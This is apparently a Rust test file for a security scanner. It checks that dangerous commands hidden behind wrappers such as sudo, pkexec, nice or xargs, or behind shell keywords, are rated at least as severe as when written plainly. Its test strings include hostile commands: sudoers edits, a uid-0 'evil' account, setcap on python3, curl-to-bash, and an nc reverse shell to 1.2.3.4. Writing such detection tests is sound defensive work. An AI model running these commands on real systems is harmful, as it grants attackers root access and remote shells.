//! What only starts a command does not hide it (0.40.68): each wrapper has its own options
//! (`sudo -n` takes no value, `nice -n 10` does, `-nu root` written together), the shell's keywords
//! and `NAME=value` settings lead into the command, and `pkexec`, `run0`, `systemd-run`, `runuser`,
//! `time`, `chrt`, `taskset`, `unshare`, `nsenter`, `flock`, `xargs`, `chroot` and `setpriv` start
//! the program after their own words. Each line is judged at least as the command without them.

use scanner::config::Config;
use scanner::modules::common::analyze_command;
use scanner::Severity;

fn worst(line: &str) -> Option<Severity> {
    analyze_command(line, &Config::default()).iter().map(|i| i.severity).max()
}

#[test]
fn a_command_behind_a_wrapper_or_a_keyword_is_judged_as_itself() {
    for (line, plain) in [
        ("sudo -n usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("sudo -n tee -a /etc/sudoers", "tee -a /etc/sudoers"),
        ("sudo -nu root useradd -o -u 0 evil", "useradd -o -u 0 evil"),
        ("curl http://1.2.3.4/x | sudo -n bash", "curl http://1.2.3.4/x | bash"),
        ("doas -n usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("command -p usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("sudo --user root usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("sudo -u root usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("if true; then usermod -aG sudo anna; fi", "usermod -aG sudo anna"),
        ("{ usermod -aG sudo anna; }", "usermod -aG sudo anna"),
        ("! usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("while read l; do tee -a /etc/sudoers; done", "tee -a /etc/sudoers"),
        ("LANG=C usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("LANG=C setcap cap_setuid+ep /usr/bin/python3", "setcap cap_setuid+ep /usr/bin/python3"),
        ("pkexec usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("pkexec --user root usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("run0 usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("run0 -u root usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("systemd-run usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("systemd-run -p User=root --unit x usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("xargs usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("xargs -n 1 usermod -aG sudo", "usermod -aG sudo"),
        ("time usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("time -f %e usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("chroot / usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("chroot --userspec=0:0 / usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("runuser -u root -- usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("ionice -c 3 usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("stdbuf -o L usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("exec -a x usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("nice -n 10 usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("nice -10 usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("timeout -s KILL 10 usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("chrt -f 99 usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("taskset 0x3 usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("taskset -c 0-3 usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("unshare -r usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("nsenter -t 1 -m usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("flock /run/x.lock usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("flock -w 5 /run/x.lock usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("setpriv --reuid 0 usermod -aG sudo anna", "usermod -aG sudo anna"),
        ("sudo -n nc -e /bin/sh 1.2.3.4 443", "nc -e /bin/sh 1.2.3.4 443"),
        ("sudo env LANG=C nice -n 5 usermod -aG sudo anna", "usermod -aG sudo anna"),
    ] {
        let level = worst(plain).expect("the plain line is judged");
        assert!(level >= Severity::High, "{plain}: {level:?}");
        let got = worst(line);
        assert!(got >= Some(level), "{line}: {got:?}, wanted at least {level:?}");
    }
}
